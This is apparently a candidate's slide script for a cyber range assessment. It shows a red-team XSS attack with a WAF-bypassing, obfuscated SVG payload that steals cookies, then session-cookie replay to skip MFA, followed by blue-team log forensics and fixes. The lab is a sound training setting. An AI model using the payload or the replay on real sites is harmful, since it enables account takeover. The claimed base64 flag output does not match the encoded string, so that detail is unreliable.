# 15-20 Minute Live Presentation & Demo Blueprint
**Title**: Practical Assessment: Cyber Range Engineering (Red vs. Blue Lab)  
**Company**: PT Nauli Mula Data  
**Candidate / Role**: Cybersecurity Engineer (Lab & Range Developer)  
**Scenario**: "Cookies Reuse & MFA Bypass (Scenario 75)"  

---

## ⏱️ Presentation Timing & Agenda Breakdown

| Slide / Section | Topic | Allocated Time | Format |
|---|---|---|---|
| **Section 1** | Executive Summary & Scenario Context | 0:00 - 2:00 (2 min) | Slide presentation |
| **Section 2** | Lab Architecture & Proxmox Deployment | 2:00 - 5:00 (3 min) | Architecture & Specs |
| **Section 3** | **Live Demo Part 1: Red Team Attack Chain** | 5:00 - 10:00 (5 min) | Terminal & Browser Demo |
| **Section 4** | **Live Demo Part 2: Blue Team Log Forensics** | 10:00 - 15:00 (5 min) | SSH & Log Analysis Demo |
| **Section 5** | Remediation, Security Hardening & Conclusion | 15:00 - 18:00 (3 min) | Defense Engineering |
| **Q&A** | Questions & Answers with Assessment Panel | 18:00 - 20:00 (2 min) | Interactive |

---

## 📋 Detailed Slide Deck & Presenter Script

### 🎬 SLIDE 1: Title & Executive Introduction
* **Slide Content**:
  * **Project**: Cyber Range Engineering Practical Lab
  * **Scenario**: Admin Feedback System - Session Replay & MFA Bypass
  * **Key Pillars**: Proxmox Automation | Offensive Exploitation (Red) | Telemetry Forensics (Blue)
* **Presenter Script**:
  > *"Good morning / afternoon, interviewers and engineering team at PT Nauli Mula Data. Today, I am excited to present my end-to-end Cyber Range Lab solution for Scenario 75. In this presentation, I will walk you through the containerized Proxmox architecture, demonstrate a live 3-phase offensive exploit chain from reconnaissance to MFA bypass, and conclude by demonstrating how a SOC analyst would detect, hunt, and correlate this exact incident through telemetry forensics."*

---

### 🏗️ SLIDE 2: Lab Architecture & Proxmox Provisioning
* **Slide Content**:
  * **Infrastructure**: Debian/Ubuntu Linux VM deployed on Proxmox VE (`feedback.admin.local`).
  * **Services**:
    * Web Application: Node.js Express service running on custom HTTP Port `3075`.
    * Blue Team SSH Access: Configured on custom Port `2275` (`analyst` / `blue_team_rocks`).
  * **Storage & Telemetry**: Dual logging engine streaming Nginx-compatible access logs and security error logs to `/opt/admin/logs`.
  * **Automation**: Single bash script (`setup_vm.sh`) and Cloud-Init template for instant instantiation.
* **Presenter Script**:
  > *"To ensure seamless deployment in a Proxmox hypervisor environment, the entire lab is containerized with Docker and fully automated via cloud-init and bash provisioning. We isolated the vulnerable web service on HTTP port 3075 and provided dedicated, least-privilege SSH access for the Blue Team on port 2275. The application features a custom dual-stream logger writing raw access and security error telemetry into `/opt/admin/logs`."*

---

### 🔴 SLIDE 3 & LIVE DEMO: Red Team Exploit Chain (Phases 1-3)
* **Demo Steps to Execute**:
  1. **Phase 1 (Recon)**:
     ```bash
     curl -I http://localhost:3075/
     curl -s http://localhost:3075/robots.txt
     ```
     *Show `X-Powered-By: Node.js`, `pre_mfa_session` cookie with `HttpOnly: false`, and disallowed `/api/verify-mfa`.*
  2. **Phase 2 (WAF Bypass & XSS)**:
     ```bash
     # 1. Standard <script> blocked (HTTP 403)
     curl -i -X POST http://localhost:3075/api/feedback \
       -H "Content-Type: application/json" \
       -d '{"author":"test","comments":"<script>alert(1)</script>"}'

     # 2. Bypass with <svg> and obfuscated bracket notation
     curl -i -X POST http://localhost:3075/api/feedback \
       -H "Content-Type: application/json" \
       -d '{"author":"attacker","comments":"<svg onload=\"fetch(\x27/api/exfiltrate?cookie=\x27+encodeURIComponent(window[\x27docu\x27+\x27ment\x27][\x27coo\x27+\x27kie\x27]))\">"}'
     ```
  3. **Phase 3 (MFA Bypass & Victory Flag)**:
     ```bash
     curl -s http://localhost:3075/dashboard --cookie "session_id=adm_sess_9a8b7c6d5e4f3a2b1c" | grep -A 2 "flag-value"
     ```
     *Highlight victory flag: `SCENARIO75{RED_C00k13_MFA_Byp4ss_0wn3d}`.*
* **Presenter Script**:
  > *"As demonstrated, our Red Team attack chain successfully exploits three chained vulnerabilities: reconnaissance via exposed headers and robots.txt, bypassing the naive WAF regex filter via HTML5 SVG tags and bracket notation obfuscation to exfiltrate cookies, and finally replaying the stolen `adm_sess` cookie to completely bypass MFA and capture the final flag inside the administrative dashboard."*

---

### 🔵 SLIDE 4 & LIVE DEMO: Blue Team Log Forensics & Threat Hunting
* **Demo Steps to Execute**:
  1. **SSH Login**:
     ```bash
     ssh -p 2275 analyst@localhost
     cd /opt/admin/logs
     ```
  2. **Log Forensics & Attacker Footprint**:
     ```bash
     # Find attacker IP and User-Agent
     awk -F'"' '{print $1, $6}' access.log | sort | uniq -c
     # Check unauthorized 200 OK dashboard access at 18:51:55
     grep "dashboard" access.log
     ```
  3. **Threat Hunting & Anomaly Detection**:
     ```bash
     # Find WAF block for <script> at 18:50:15
     grep "WAF" error.log
     # Verify attacker never hit MFA endpoint
     grep "10.10.14.50" access.log | grep "verify-mfa"
     # Find CRITICAL anomaly at 18:53:10
     grep "CRITICAL" error.log
     ```
  4. **Base64 Decode Victory Flag**:
     ```bash
     echo "UEhBTlRPTUdSSUR7QkxVRV9MMGdfSHVudDNyX000c3Qzcn0=" | base64 -d
     ```
     *Yields: `SCENARIO75{BLUE_L0G_HUnt3r_M4st3r}`.*
* **Presenter Script**:
  > *"Switching to the Blue Team perspective, our logs tell a clear, chronological forensic story. Through access and error log correlation, an analyst identifies the attacker's IP (10.10.14.50), tracks the initial WAF block at 18:50:15, confirms that the attacker bypassed MFA, and flags the critical cookie reuse anomaly at 18:53:10. Decoding the exfiltrated header data yields the final Blue Team flag: `SCENARIO75{BLUE_L0G_HUnt3r_M4st3r}`."*

---

### 🛡️ SLIDE 5: Root Cause Remediation & Hardening Recommendations
* **Slide Content**:
  1. **Enforce Secure Cookie Attributes**: Set `HttpOnly=true`, `Secure=true`, and `SameSite=Strict`.
  2. **Defense-in-Depth Input Sanitization**: Replace custom regex filters with contextual DOM output encoding and strict Content Security Policy (CSP) headers.
  3. **Cryptographic Session & MFA State Binding**: Bind session IDs to server-side MFA verification states, client TLS certificates, and IP session pools.
  4. **Real-time SIEM Detection**: Deploy detection rules for sudden IP/User-Agent changes on existing session tokens.
* **Presenter Script**:
  > *"To fix these vulnerabilities in a production enterprise environment, we must eliminate client-side cookie access with `HttpOnly`, implement strict CSP headers to eliminate XSS, and strictly validate session tokens against server-side MFA session states in Redis or DB."*

---

### ❓ SLIDE 6: Q&A & Wrap-Up
* **Presenter Script**:
  > *"Thank you for your time and attention. I am now open to any questions regarding the lab architecture, exploit mechanics, or provisioning design."*
